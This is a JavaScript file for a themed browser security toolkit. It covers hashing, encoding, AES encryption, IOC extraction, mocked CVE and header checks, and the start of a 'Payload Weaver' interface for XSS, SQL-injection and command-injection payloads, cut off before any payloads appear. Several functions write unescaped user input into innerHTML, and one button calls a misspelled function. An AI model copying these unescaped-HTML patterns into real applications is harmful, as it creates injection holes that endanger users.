// Spidey Handy Tool - Main JavaScript
class SpideyTool {
    constructor() {
        this.currentTool = null;
        this.init();
    }

    init() {
        this.setupNavigation();
        this.setupEventListeners();
        this.showWelcomeScreen();
    }

    setupNavigation() {
        const navLinks = document.querySelectorAll('.nav-section a');
        navLinks.forEach(link => {
            link.addEventListener('click', (e) => {
                e.preventDefault();
                const toolName = link.dataset.tool;
                this.loadTool(toolName);
                
                // Update active state
                navLinks.forEach(l => l.classList.remove('active'));
                link.classList.add('active');
            });
        });
    }

    setupEventListeners() {
        // Add any global event listeners here
        document.addEventListener('keydown', (e) => {
            if (e.key === 'Escape') {
                this.showWelcomeScreen();
            }
        });
    }

    showWelcomeScreen() {
        const container = document.getElementById('tool-container');
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        
        title.textContent = 'Welcome to Spidey Handy Tool';
        description.textContent = 'Select a tool from the sidebar to get started';
        
        container.innerHTML = `
            <div class="welcome-screen">
                <div class="hero-icon">
                    <i class="fas fa-spider"></i>
                </div>
                <h1>Spidey Handy Tool</h1>
                <p>Your High-Tech Security Toolkit</p>
                <div class="feature-grid">
                    <div class="feature-card">
                        <i class="fas fa-fingerprint"></i>
                        <h3>Cryptography</h3>
                        <p>Hash, encode, and encrypt your data</p>
                    </div>
                    <div class="feature-card">
                        <i class="fas fa-search"></i>
                        <h3>Threat Intelligence</h3>
                        <p>Analyze IOCs and vulnerabilities</p>
                    </div>
                    <div class="feature-card">
                        <i class="fas fa-shield-alt"></i>
                        <h3>Web Security</h3>
                        <p>Test and analyze web applications</p>
                    </div>
                    <div class="feature-card">
                        <i class="fas fa-terminal"></i>
                        <h3>Pen Testing</h3>
                        <p>Generate payloads and validate files</p>
                    </div>
                    <div class="feature-card">
                        <i class="fas fa-cogs"></i>
                        <h3>AI Security</h3>
                        <p>Build and test AI protocols</p>
                    </div>
                    <div class="feature-card">
                        <i class="fas fa-graduation-cap"></i>
                        <h3>Learning</h3>
                        <p>Expand your security knowledge</p>
                    </div>
                </div>
            </div>
        `;
        
        // Remove active state from all nav links
        document.querySelectorAll('.nav-section a').forEach(l => l.classList.remove('active'));
    }

    loadTool(toolName) {
        this.currentTool = toolName;
        const container = document.getElementById('tool-container');
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');

        switch(toolName) {
            case 'hash-slinger':
                this.loadHashSlinger();
                break;
            case 'web-code':
                this.loadWebCodeConverter();
                break;
            case 'cipher-web':
                this.loadCipherWebEncryptor();
                break;
            case 'tracker-extractor':
                this.loadTrackerExtractor();
                break;
            case 'villain-feed':
                this.loadVillainFeed();
                break;
            case 'trap-scanner':
                this.loadTrapScanner();
                break;
            case 'boundary-check':
                this.loadBoundaryCheck();
                break;
            case 'path-tracer':
                this.loadPathTracer();
                break;
            case 'payload-weaver':
                this.loadPayloadWeaver();
                break;
            case 'packet-validator':
                this.loadPacketValidator();
                break;
            case 'protocol-builder':
                this.loadProtocolBuilder();
                break;
            case 'integrity-shield':
                this.loadIntegrityShield();
                break;
            case 'daily-bugle':
                this.loadDailyBugle();
                break;
            case 'suit-ai':
                this.loadSuitAI();
                break;
            default:
                this.showWelcomeScreen();
        }
    }

    // Web-Shooter Lab Tools
    loadHashSlinger() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Hash Slinger';
        description.textContent = 'Generate MD5, SHA1, SHA256, and SHA512 fingerprints for any data string';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-fingerprint"></i> Hash Slinger</h3>
                    <p>Generate cryptographic hashes for any text input</p>
                </div>
                
                <div class="input-group">
                    <label for="hash-input">Input Text:</label>
                    <textarea id="hash-input" placeholder="Enter text to hash..." rows="4"></textarea>
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.generateHashes()">
                    <i class="fas fa-fingerprint"></i> Generate Hashes
                </button>
                
                <div class="result-container" id="hash-results" style="display: none;">
                    <h4>Hash Results:</h4>
                    <div class="result-content" id="hash-output"></div>
                </div>
            </div>
        `;
    }

    generateHashes() {
        const input = document.getElementById('hash-input').value;
        if (!input.trim()) {
            this.showAlert('Please enter some text to hash', 'warning');
            return;
        }

        const results = `
            <div style="margin-bottom: 15px;">
                <strong>MD5:</strong>
                <div style="display: flex; align-items: center; gap: 10px;">
                    <code style="flex: 1; word-break: break-all;">${CryptoJS.MD5(input).toString()}</code>
                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${CryptoJS.MD5(input).toString()}')">Copy</button>
                </div>
            </div>
            <div style="margin-bottom: 15px;">
                <strong>SHA1:</strong>
                <div style="display: flex; align-items: center; gap: 10px;">
                    <code style="flex: 1; word-break: break-all;">${CryptoJS.SHA1(input).toString()}</code>
                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${CryptoJS.SHA1(input).toString()}')">Copy</button>
                </div>
            </div>
            <div style="margin-bottom: 15px;">
                <strong>SHA256:</strong>
                <div style="display: flex; align-items: center; gap: 10px;">
                    <code style="flex: 1; word-break: break-all;">${CryptoJS.SHA256(input).toString()}</code>
                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${CryptoJS.SHA256(input).toString()}')">Copy</button>
                </div>
            </div>
            <div style="margin-bottom: 15px;">
                <strong>SHA512:</strong>
                <div style="display: flex; align-items: center; gap: 10px;">
                    <code style="flex: 1; word-break: break-all;">${CryptoJS.SHA512(input).toString()}</code>
                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${CryptoJS.SHA512(input).toString()}')">Copy</button>
                </div>
            </div>
        `;

        document.getElementById('hash-output').innerHTML = results;
        document.getElementById('hash-results').style.display = 'block';
    }

    loadWebCodeConverter() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Web-Code Converter';
        description.textContent = 'Encode or decode data into different machine formats for stealthy transmission';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-code"></i> Web-Code Converter</h3>
                    <p>Convert between Base64, Hex, and Binary formats</p>
                </div>
                
                <div class="input-group">
                    <label for="conversion-input">Input Text:</label>
                    <textarea id="conversion-input" placeholder="Enter text to convert..." rows="4"></textarea>
                </div>
                
                <div class="input-group">
                    <label for="conversion-type">Conversion Type:</label>
                    <select id="conversion-type">
                        <option value="base64-encode">Base64 Encode</option>
                        <option value="base64-decode">Base64 Decode</option>
                        <option value="hex-encode">Hex Encode</option>
                        <option value="hex-decode">Hex Decode</option>
                        <option value="binary-encode">Binary Encode</option>
                        <option value="binary-decode">Binary Decode</option>
                    </select>
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.performConversion()">
                    <i class="fas fa-sync"></i> Convert
                </button>
                
                <div class="result-container" id="conversion-results" style="display: none;">
                    <h4>Conversion Result:</h4>
                    <div class="result-content" id="conversion-output"></div>
                </div>
            </div>
        `;
    }

    performConversion() {
        const input = document.getElementById('conversion-input').value;
        const type = document.getElementById('conversion-type').value;
        
        if (!input.trim()) {
            this.showAlert('Please enter some text to convert', 'warning');
            return;
        }

        let result = '';
        
        try {
            switch(type) {
                case 'base64-encode':
                    result = btoa(input);
                    break;
                case 'base64-decode':
                    result = atob(input);
                    break;
                case 'hex-encode':
                    result = Array.from(new TextEncoder().encode(input))
                        .map(b => b.toString(16).padStart(2, '0'))
                        .join('');
                    break;
                case 'hex-decode':
                    result = new TextDecoder().decode(
                        new Uint8Array(input.match(/.{1,2}/g).map(byte => parseInt(byte, 16)))
                    );
                    break;
                case 'binary-encode':
                    result = Array.from(new TextEncoder().encode(input))
                        .map(b => b.toString(2).padStart(8, '0'))
                        .join(' ');
                    break;
                case 'binary-decode':
                    result = new TextDecoder().decode(
                        new Uint8Array(input.split(' ').map(b => parseInt(b, 2)))
                    );
                    break;
            }
            
            document.getElementById('conversion-output').innerHTML = `
                <div style="display: flex; align-items: center; gap: 10px;">
                    <code style="flex: 1; word-break: break-all;">${result}</code>
                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${result.replace(/'/g, "\\'")}')">Copy</button>
                </div>
            `;
            document.getElementById('conversion-results').style.display = 'block';
            
        } catch (error) {
            this.showAlert('Conversion failed: ' + error.message, 'error');
        }
    }

    loadCipherWebEncryptor() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Cipher-Web Encryptor';
        description.textContent = 'Uses high-level encryption to lock messages so only those with the Access Key can read them';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-lock"></i> Cipher-Web Encryptor</h3>
                    <p>AES encryption for secure message transmission</p>
                </div>
                
                <div class="tab-nav">
                    <button class="active" onclick="spideyTool.switchTab('encrypt')">Encrypt</button>
                    <button onclick="spideyTool.switchTab('decrypt')">Decrypt</button>
                </div>
                
                <div id="encrypt-tab" class="tab-content active">
                    <div class="input-group">
                        <label for="encrypt-input">Message to Encrypt:</label>
                        <textarea id="encrypt-input" placeholder="Enter your secret message..." rows="4"></textarea>
                    </div>
                    
                    <div class="input-group">
                        <label for="encrypt-key">Encryption Key:</label>
                        <input type="password" id="encrypt-key" placeholder="Enter encryption key...">
                    </div>
                    
                    <button class="btn btn-primary" onclick="spideyTool.encryptMessage()">
                        <i class="fas fa-lock"></i> Encrypt Message
                    </button>
                </div>
                
                <div id="decrypt-tab" class="tab-content">
                    <div class="input-group">
                        <label for="decrypt-input">Encrypted Message:</label>
                        <textarea id="decrypt-input" placeholder="Paste encrypted message..." rows="4"></textarea>
                    </div>
                    
                    <div class="input-group">
                        <label for="decrypt-key">Decryption Key:</label>
                        <input type="password" id="decrypt-key" placeholder="Enter decryption key...">
                    </div>
                    
                    <button class="btn btn-secondary" onclick="spideyTool.decryptMessage()">
                        <i class="fas fa-unlock"></i> Decrypt Message
                    </button>
                </div>
                
                <div class="result-container" id="cipher-results" style="display: none;">
                    <h4 id="cipher-result-title">Result:</h4>
                    <div class="result-content" id="cipher-output"></div>
                </div>
            </div>
        `;
    }

    switchTab(tab) {
        document.querySelectorAll('.tab-nav button').forEach(btn => btn.classList.remove('active'));
        document.querySelectorAll('.tab-content').forEach(content => content.classList.remove('active'));
        
        if (tab === 'encrypt') {
            document.querySelector('.tab-nav button:first-child').classList.add('active');
            document.getElementById('encrypt-tab').classList.add('active');
        } else {
            document.querySelector('.tab-nav button:last-child').classList.add('active');
            document.getElementById('decrypt-tab').classList.add('active');
        }
    }

    encryptMessage() {
        const message = document.getElementById('encrypt-input').value;
        const key = document.getElementById('encrypt-key').value;
        
        if (!message || !key) {
            this.showAlert('Please enter both message and encryption key', 'warning');
            return;
        }

        try {
            const encrypted = CryptoJS.AES.encrypt(message, key).toString();
            
            document.getElementById('cipher-result-title').textContent = 'Encrypted Message:';
            document.getElementById('cipher-output').innerHTML = `
                <div style="display: flex; align-items: center; gap: 10px;">
                    <code style="flex: 1; word-break: break-all;">${encrypted}</code>
                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${encrypted.replace(/'/g, "\\'")}')">Copy</button>
                </div>
            `;
            document.getElementById('cipher-results').style.display = 'block';
            
        } catch (error) {
            this.showAlert('Encryption failed: ' + error.message, 'error');
        }
    }

    decryptMessage() {
        const encrypted = document.getElementById('decrypt-input').value;
        const key = document.getElementById('decrypt-key').value;
        
        if (!encrypted || !key) {
            this.showAlert('Please enter both encrypted message and decryption key', 'warning');
            return;
        }

        try {
            const decrypted = CryptoJS.AES.decrypt(encrypted, key).toString(CryptoJS.enc.Utf8);
            
            if (!decrypted) {
                throw new Error('Invalid key or corrupted message');
            }
            
            document.getElementById('cipher-result-title').textContent = 'Decrypted Message:';
            document.getElementById('cipher-output').innerHTML = `
                <div style="display: flex; align-items: center; gap: 10px;">
                    <code style="flex: 1; word-break: break-all;">${decrypted}</code>
                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${decrypted.replace(/'/g, "\\'")}')">Copy</button>
                </div>
            `;
            document.getElementById('cipher-results').style.display = 'block';
            
        } catch (error) {
            this.showAlert('Decryption failed: ' + error.message, 'error');
        }
    }

    // Spidey-Sense Tools
    loadTrackerExtractor() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Tracker Extractor';
        description.textContent = 'Automatically pulls Indicators of Compromise (IOCs) like malicious IPs and hashes out of raw text';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-search"></i> Tracker Extractor</h3>
                    <p>Extract IOCs from logs and text data</p>
                </div>
                
                <div class="input-group">
                    <label for="ioc-input">Paste Logs or Text:</label>
                    <textarea id="ioc-input" placeholder="Paste your logs, firewall rules, or any text containing IOCs..." rows="8"></textarea>
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.extractIOCs()">
                    <i class="fas fa-search"></i> Extract IOCs
                </button>
                
                <div class="result-container" id="ioc-results" style="display: none;">
                    <h4>Extracted Indicators:</h4>
                    <div class="result-content" id="ioc-output"></div>
                </div>
            </div>
        `;
    }

    extractIOCs() {
        const input = document.getElementById('ioc-input').value;
        if (!input.trim()) {
            this.showAlert('Please paste some text to analyze', 'warning');
            return;
        }

        // Regex patterns for IOCs
        const patterns = {
            'IP Addresses': /\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b/g,
            'URLs': /https?:\/\/[^\s<>"{}|\\^`[\]]+/gi,
            'Email Addresses': /\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b/g,
            'MD5 Hashes': /\b[a-fA-F0-9]{32}\b/g,
            'SHA1 Hashes': /\b[a-fA-F0-9]{40}\b/g,
            'SHA256 Hashes': /\b[a-fA-F0-9]{64}\b/g,
            'Domains': /\b[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}\b/g
        };

        let results = '';
        let foundAny = false;

        for (const [type, pattern] of Object.entries(patterns)) {
            const matches = input.match(pattern);
            if (matches && matches.length > 0) {
                foundAny = true;
                const uniqueMatches = [...new Set(matches)];
                results += `
                    <div style="margin-bottom: 20px;">
                        <strong>${type} (${uniqueMatches.length}):</strong>
                        <div style="max-height: 150px; overflow-y: auto; margin-top: 10px;">
                            ${uniqueMatches.map(match => `
                                <div style="display: flex; align-items: center; gap: 10px; margin-bottom: 5px;">
                                    <code style="flex: 1; font-size: 0.9rem;">${match}</code>
                                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${match}')">Copy</button>
                                </div>
                            `).join('')}
                        </div>
                    </div>
                `;
            }
        }

        if (!foundAny) {
            results = '<p>No indicators of compromise found in the provided text.</p>';
        }

        document.getElementById('ioc-output').innerHTML = results;
        document.getElementById('ioc-results').style.display = 'block';
    }

    loadVillainFeed() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Villain-Feed';
        description.textContent = 'Connects to the CVE database to show the latest digital threats roaming the city';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-bug"></i> Villain-Feed</h3>
                    <p>Latest CVE vulnerabilities and security threats</p>
                </div>
                
                <div class="input-group">
                    <label for="cve-search">Search CVEs:</label>
                    <input type="text" id="cve-search" placeholder="Enter CVE ID (e.g., CVE-2023-1234) or keyword...">
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.searchCVEs()">
                    <i class="fas fa-search"></i> Search Vulnerabilities
                </button>
                
                <button class="btn btn-secondary" onclick="spideyTool.loadRecentCVEs()">
                    <i class="fas fa-clock"></i> Load Recent CVEs
                </button>
                
                <div class="result-container" id="cve-results" style="display: none;">
                    <h4>CVE Results:</h4>
                    <div class="result-content" id="cve-output"></div>
                </div>
            </div>
        `;
    }

    searchCVEs() {
        const searchTerm = document.getElementById('cve-search').value;
        if (!searchTerm.trim()) {
            this.showAlert('Please enter a CVE ID or search term', 'warning');
            return;
        }

        // Simulate CVE search (in real app, would call CVE API)
        const mockCVEs = [
            {
                id: 'CVE-2023-1234',
                description: 'Critical buffer overflow vulnerability in web server',
                severity: 'CRITICAL',
                cvss: 9.8,
                published: '2023-06-15'
            },
            {
                id: 'CVE-2023-5678',
                description: 'Cross-site scripting in authentication module',
                severity: 'HIGH',
                cvss: 8.1,
                published: '2023-06-14'
            }
        ];

        this.displayCVEs(mockCVEs.filter(cve => 
            cve.id.toLowerCase().includes(searchTerm.toLowerCase()) ||
            cve.description.toLowerCase().includes(searchTerm.toLowerCase())
        ));
    }

    loadRecentCVEs() {
        // Simulate loading recent CVEs
        const mockCVEs = [
            {
                id: 'CVE-2023-9999',
                description: 'Remote code execution in database connector',
                severity: 'CRITICAL',
                cvss: 9.9,
                published: '2023-06-20'
            },
            {
                id: 'CVE-2023-8888',
                description: 'SQL injection in admin panel',
                severity: 'HIGH',
                cvss: 8.5,
                published: '2023-06-19'
            },
            {
                id: 'CVE-2023-7777',
                description: 'Information disclosure in file upload',
                severity: 'MEDIUM',
                cvss: 6.1,
                published: '2023-06-18'
            }
        ];

        this.displayCVEs(mockCVEs);
    }

    displayCVEs(cves) {
        if (cves.length === 0) {
            document.getElementById('cve-output').innerHTML = '<p>No CVEs found matching your search.</p>';
        } else {
            const results = cves.map(cve => `
                <div style="border: 1px solid var(--border-color); border-radius: 8px; padding: 15px; margin-bottom: 15px;">
                    <div style="display: flex; justify-content: space-between; align-items: start; margin-bottom: 10px;">
                        <h5 style="color: var(--accent-cyan); margin: 0;">${cve.id}</h5>
                        <span style="background: ${
                            cve.severity === 'CRITICAL' ? 'var(--accent-red)' :
                            cve.severity === 'HIGH' ? '#ff6b6b' :
                            cve.severity === 'MEDIUM' ? 'var(--accent-yellow)' : '#4ecdc4'
                        }; color: white; padding: 4px 8px; border-radius: 4px; font-size: 0.8rem;">
                            ${cve.severity}
                        </span>
                    </div>
                    <p style="margin-bottom: 10px; color: var(--text-secondary);">${cve.description}</p>
                    <div style="display: flex; gap: 20px; font-size: 0.9rem; color: var(--text-secondary);">
                        <span><strong>CVSS:</strong> ${cve.cvss}</span>
                        <span><strong>Published:</strong> ${cve.published}</span>
                    </div>
                </div>
            `).join('');

            document.getElementById('cve-output').innerHTML = results;
        }
        
        document.getElementById('cve-results').style.display = 'block';
    }

    loadTrapScanner() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Trap-Scanner';
        description.textContent = 'Decodes QR codes and runs a safety check to ensure they don\'t lead to a villain\'s trap';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-qrcode"></i> Trap-Scanner</h3>
                    <p>QR Code Decoder and Safety Analyzer</p>
                </div>
                
                <div class="input-group">
                    <label for="qr-input">Upload QR Code Image:</label>
                    <input type="file" id="qr-input" accept="image/*" onchange="spideyTool.handleQRUpload(event)">
                </div>
                
                <div id="qr-preview" style="text-align: center; margin: 20px 0; display: none;">
                    <img id="qr-image" style="max-width: 300px; max-height: 300px; border: 2px solid var(--border-color); border-radius: 8px;">
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.scanQRCode()" id="scan-btn" disabled>
                    <i class="fas fa-qrcode"></i> Scan QR Code
                </button>
                
                <div class="result-container" id="qr-results" style="display: none;">
                    <h4>QR Code Analysis:</h4>
                    <div class="result-content" id="qr-output"></div>
                </div>
            </div>
        `;
    }

    handleQRUpload(event) {
        const file = event.target.files[0];
        if (file) {
            const reader = new FileReader();
            reader.onload = function(e) {
                document.getElementById('qr-image').src = e.target.result;
                document.getElementById('qr-preview').style.display = 'block';
                document.getElementById('scan-btn').disabled = false;
            };
            reader.readAsDataURL(file);
        }
    }

    scanQRCode() {
        // Simulate QR code scanning (in real app, would use QR code library)
        const mockResults = [
            { type: 'URL', content: 'https://example.com', safe: true },
            { type: 'Text', content: 'Sample QR Code Data', safe: true },
            { type: 'WiFi', content: 'Network: TestNetwork', safe: true }
        ];

        const randomResult = mockResults[Math.floor(Math.random() * mockResults.length)];
        
        const safetyAnalysis = this.analyzeQRContent(randomResult.content);
        
        document.getElementById('qr-output').innerHTML = `
            <div style="margin-bottom: 15px;">
                <strong>Type:</strong> ${randomResult.type}
            </div>
            <div style="margin-bottom: 15px;">
                <strong>Content:</strong> 
                <div style="display: flex; align-items: center; gap: 10px; margin-top: 5px;">
                    <code style="flex: 1; word-break: break-all;">${randomResult.content}</code>
                    <button class="copy-btn" onclick="spideyTool.copyToClipboard('${randomResult.content}')">Copy</button>
                </div>
            </div>
            <div style="margin-bottom: 15px;">
                <strong>Safety Analysis:</strong>
                <div style="margin-top: 10px; padding: 10px; background: ${
                    safetyAnalysis.safe ? 'rgba(0, 255, 0, 0.1)' : 'rgba(220, 20, 60, 0.1)'
                }; border: 1px solid ${
                    safetyAnalysis.safe ? '#00ff00' : 'var(--accent-red)'
                }; border-radius: 4px;">
                    <div style="display: flex; align-items: center; gap: 10px;">
                        <i class="fas fa-${safetyAnalysis.safe ? 'check-circle' : 'exclamation-triangle'}" 
                           style="color: ${safetyAnalysis.safe ? '#00ff00' : 'var(--accent-red)'};"></i>
                        <span>${safetyAnalysis.message}</span>
                    </div>
                    ${safetyAnalysis.warnings.length > 0 ? `
                        <div style="margin-top: 10px;">
                            <strong>Warnings:</strong>
                            <ul style="margin: 5px 0; padding-left: 20px;">
                                ${safetyAnalysis.warnings.map(w => `<li>${w}</li>`).join('')}
                            </ul>
                        </div>
                    ` : ''}
                </div>
            </div>
        `;
        
        document.getElementById('qr-results').style.display = 'block';
    }

    analyzeQRContent(content) {
        const warnings = [];
        let safe = true;
        let message = 'This QR code appears to be safe.';

        // Check for suspicious URLs
        if (content.includes('http')) {
            const suspiciousPatterns = ['bit.ly', 'tinyurl.com', 'short.link', 'download', 'install'];
            if (suspiciousPatterns.some(pattern => content.includes(pattern))) {
                warnings.push('Contains URL shortener or download-related link');
                safe = false;
                message = 'Caution: This QR code contains a potentially suspicious link.';
            }
        }

        // Check for executable content
        if (content.includes('.exe') || content.includes('.bat') || content.includes('.cmd')) {
            warnings.push('Contains executable file references');
            safe = false;
            message = 'Warning: This QR code references executable files.';
        }

        return { safe, message, warnings };
    }

    // Wall-Crawler Tools
    loadBoundaryCheck() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Boundary Check';
        description.textContent = 'Analyzes if a website has strong walls (CSP, HSTS) or if it\'s easy to climb into';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-shield-alt"></i> Boundary Check</h3>
                    <p>Security Header Analyzer</p>
                </div>
                
                <div class="input-group">
                    <label for="url-input">Website URL:</label>
                    <input type="url" id="url-input" placeholder="https://example.com">
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.checkHeaders()">
                    <i class="fas fa-shield-alt"></i> Check Security Headers
                </button>
                
                <div class="result-container" id="header-results" style="display: none;">
                    <h4>Security Header Analysis:</h4>
                    <div class="result-content" id="header-output"></div>
                </div>
            </div>
        `;
    }

    checkHeaders() {
        const url = document.getElementById('url-input').value;
        if (!url.trim()) {
            this.showAlert('Please enter a URL to check', 'warning');
            return;
        }

        // Simulate header checking (in real app, would make actual HTTP request)
        const mockHeaders = {
            'Content-Security-Policy': "default-src 'self'",
            'X-Frame-Options': 'DENY',
            'X-Content-Type-Options': 'nosniff',
            'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
            'X-XSS-Protection': '1; mode=block',
            'Referrer-Policy': 'strict-origin-when-cross-origin'
        };

        const securityHeaders = [
            { name: 'Content-Security-Policy', importance: 'HIGH', description: 'Prevents XSS attacks' },
            { name: 'X-Frame-Options', importance: 'MEDIUM', description: 'Prevents clickjacking' },
            { name: 'X-Content-Type-Options', importance: 'MEDIUM', description: 'Prevents MIME-type sniffing' },
            { name: 'Strict-Transport-Security', importance: 'HIGH', description: 'Enforces HTTPS' },
            { name: 'X-XSS-Protection', importance: 'LOW', description: 'Legacy XSS protection' },
            { name: 'Referrer-Policy', importance: 'MEDIUM', description: 'Controls referrer information' }
        ];

        let results = '';
        let score = 0;
        let maxScore = 0;

        securityHeaders.forEach(header => {
            const present = mockHeaders[header.name];
            maxScore += header.importance === 'HIGH' ? 3 : header.importance === 'MEDIUM' ? 2 : 1;
            
            if (present) {
                score += header.importance === 'HIGH' ? 3 : header.importance === 'MEDIUM' ? 2 : 1;
            }

            results += `
                <div style="display: flex; align-items: center; padding: 10px; margin-bottom: 10px; background: ${
                    present ? 'rgba(0, 255, 0, 0.1)' : 'rgba(220, 20, 60, 0.1)'
                }; border: 1px solid ${
                    present ? '#00ff00' : 'var(--accent-red)'
                }; border-radius: 4px;">
                    <div style="flex: 1;">
                        <div style="font-weight: bold; color: var(--text-primary);">${header.name}</div>
                        <div style="font-size: 0.9rem; color: var(--text-secondary); margin-bottom: 5px;">${header.description}</div>
                        ${present ? `<code style="font-size: 0.8rem;">${present}</code>` : '<span style="color: var(--accent-red);">Not present</span>'}
                    </div>
                    <div style="margin-left: 15px;">
                        <i class="fas fa-${present ? 'check' : 'times'}" style="color: ${present ? '#00ff00' : 'var(--accent-red)'};"></i>
                    </div>
                </div>
            `;
        });

        const percentage = Math.round((score / maxScore) * 100);
        const grade = percentage >= 80 ? 'A' : percentage >= 60 ? 'B' : percentage >= 40 ? 'C' : 'D';

        const summary = `
            <div style="background: rgba(0, 255, 255, 0.1); border: 1px solid var(--accent-cyan); border-radius: 8px; padding: 15px; margin-bottom: 20px;">
                <div style="display: flex; justify-content: space-between; align-items: center;">
                    <div>
                        <h4 style="margin: 0; color: var(--accent-cyan);">Security Score: ${percentage}%</h4>
                        <p style="margin: 5px 0 0 0; color: var(--text-secondary);">Grade: ${grade}</p>
                    </div>
                    <div style="font-size: 2rem; color: ${percentage >= 60 ? '#00ff00' : 'var(--accent-red)'};">
                        ${grade}
                    </div>
                </div>
            </div>
        `;

        document.getElementById('header-output').innerHTML = summary + results;
        document.getElementById('header-results').style.display = 'block';
    }

    loadPathTracer() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Path-Tracer';
        description.textContent = 'Follows the web of redirects to show the final destination of a suspicious link';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-route"></i> Path-Tracer</h3>
                    <p>URL Redirect Chain Analyzer</p>
                </div>
                
                <div class="input-group">
                    <label for="redirect-input">URL to Trace:</label>
                    <input type="url" id="redirect-input" placeholder="https://bit.ly/example">
                </div>
                
                <button class="btn btn-primary" onclick="spideyToolTraceRedirects()">
                    <i class="fas fa-route"></i> Trace Redirects
                </button>
                
                <div class="result-container" id="redirect-results" style="display: none;">
                    <h4>Redirect Chain:</h4>
                    <div class="result-content" id="redirect-output"></div>
                </div>
            </div>
        `;
    }

    // Stealth Suit Tools
    loadPayloadWeaver() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Payload Weaver';
        description.textContent = 'Creates wordlists and command injection strings to test the strength of your own defenses';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-terminal"></i> Payload Weaver</h3>
                    <p>Security Testing Payload Generator</p>
                </div>
                
                <div class="tab-nav">
                    <button class="active" onclick="spideyTool.switchPayloadTab('xss')">XSS</button>
                    <button onclick="spideyTool.switchPayloadTab('sql')">SQLi</button>
                    <button onclick="spideyTool.switchPayloadTab('command')">Command</button>
                    <button onclick="spideyTool.switchPayloadTab('wordlist')">Wordlist</button>
                </div>
                
                <div id="xss-tab" class="tab-content active">
                    <div class="input-group">
                        <label for="xss-target">Target Context:</label>
                        <select id="xss-target">
                            <option value="generic">Generic</option>
                            <option value="attribute">HTML Attribute</option>
                            <option value="script">Script Tag</option>
                            <option value="js">JavaScript</option>
                        </select>
                    </div>
                    <button class="btn btn-primary" onclick="spideyTool.generateXSSPayloads()">Generate XSS Payloads</button>
                </div>
                
                <div id="sql-tab" class="tab-content">
                    <div class="input-group">
                        <label for="sql-type">SQL Injection Type:</label>
                        <select id="sql-type">
                            <option value="union">UNION-based</option>
                            <option value="boolean">Boolean-based</option>
                            <option value="time">Time-based</option>
                            <option value="error">Error-based</option>
                        </select>
                    </div>
                    <button class="btn btn-primary" onclick="spideyTool.generateSQLPayloads()">Generate SQLi Payloads</button>
                </div>
                
                <div id="command-tab" class="tab-content">
                    <div class="input-group">
                        <label for="command-os">Target OS:</label>
                        <select id="command-os">
                            <option value="linux">Linux</option>
                            <option value="windows">Windows</option>
                            <option value="both">Both</option>
                        </select>
                    </div>
                    <button class="btn btn-primary" onclick="spideyTool.generateCommandPayloads()">Generate Command Payloads</button>
                </div>
                
                <div id="wordlist-tab" class="tab-content">
                    <div class="input-group">
                        <label for="wordlist-type">Wordlist Type:</label>
                        <select id="wordlist-type">
                            <option value="passwords">Passwords</option>
                            <option value="usernames">Usernames</option>
                            <option value="directories">Directories</option>
                            <option value="subdomains">Subdomains</option>
                        </select>
                    </div>
                    <div class="input-group">
                        <label for="wordlist-count">Number of entries:</label>
                        <input type="number" id="wordlist-count" value="100" min="10" max="1000">
                    </div>
                    <button class="btn btn-primary" onclick="spideyTool.generateWordlist()">Generate Wordlist</button>
                </div>
                
                <div class="result-container" id="payload-results" style="display: none;">
                    <h4>Generated Payloads:</h4>
                    <div class="result-content" id="payload-output"></div>
                </div>
            </div>
        `;
    }

    switchPayloadTab(tab) {
        document.querySelectorAll('.tab-nav button').forEach(btn => btn.classList.remove('active'));
